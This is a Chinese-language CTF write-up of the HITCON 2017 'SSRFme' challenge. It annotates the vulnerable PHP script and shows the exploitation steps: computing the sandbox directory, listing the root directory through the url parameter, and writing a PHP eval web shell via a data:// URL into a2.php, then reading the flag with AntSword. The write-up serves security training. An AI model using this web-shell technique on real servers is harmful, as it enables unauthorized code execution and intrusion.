---
title: "[HITCON 2017]SSRFme"
category: "笔记"
date: "2024-05-30T03:54:00+08:00"
slug: "buu-hitcon-2017-ssrfme"
excerpt: "可以看到他可以将我们url写入的东西进行命令执行然后存放在一个文件中，这个文件名是sandbox/拼接字符串/文件名 $sandbox = \"sandbox/\" . md5(\"orange\"…"
tags: ["CTF","BUUCTF","Web"]
image: "/assets/template/cover-cozy.jpeg"
cardPosition: "50% 50%"
---

## ssrf绕过，文件读取

![](/assets/legacy/90ac77dda8d7.webp)

```php
<?php
    if (isset($_SERVER['HTTP_X_FORWARDED_FOR'])) {    #_SERVER:服务器和执行环境信息
$http_x_headers = explode(',', $_SERVER['HTTP_X_FORWARDED_FOR']);    #explode:把字符串打散为数组 .
$_SERVER['REMOTE_ADDR'] = $http_x_headers[0];   REMOTE_ADDR:代表客户端IP
    }
echo $_SERVER["REMOTE_ADDR"];
$sandbox = "sandbox/" . md5("orange" . $_SERVER["REMOTE_ADDR"]);
@mkdir($sandbox);   mkdir:新建目录
@chdir($sandbox);    chdir:改变当前的目录
$data = shell_exec("GET " . escapeshellarg($_GET["url"]));
shell_exec:通过 shell 环境执行命令，并且将完整的输出以字符串的方式返回
escapeshellarg:把字符串转码为可以在 shell 命令里使用的参数
$_GET:通过 URL 参数（又叫 query string）传递给当前脚本的变量的数组
$info = pathinfo($_GET["filename"]);            pathinfo() :函数以数组的形式返回关于文件路径的信息。   [filename]: 不包含后缀的文件名
$dir = str_replace(".", "", basename($info["dirname"]));
str_replace() 函数替换字符串中的一些字符（区分大小写）。basename()函数返回路径中的文件名部分
@mkdir($dir);
@chdir($dir);
@file_put_contents(basename($info["basename"]), $data);  file_put_contents  将一个字符串写入文件
highlight_file(__FILE__);
?>
```

可以看到他可以将我们url写入的东西进行命令执行然后存放在一个文件中，这个文件名是sandbox/拼接字符串/文件名
$sandbox = "sandbox/" . md5("orange" . $\_SERVER\["REMOTE\_ADDR"\]);这个也就是将路径进行拼接，也就是orange和自己ip进行拼接后的md5值

```php
<?php
$b="xxx.xxx.xxx.xxx";
$a="orange".$b;
echo md5($a);
```

然后我们尝试进行命令执行

```
?url=/&filename=a1
```

![](/assets/legacy/2ed4e72d6f08.webp)

可以看到flag就放在根目录下,所以直接传入一句话木马即可

![](/assets/legacy/904ae20f61f1.webp)

```php
?url=data://text/plain,'<?php eval($_POST[a]);?>'&filename=a2.php
```

然后进行访问a2.php,直接蚁剑连终端/readflag

![](/assets/legacy/a4ca8a71ef8b.webp)
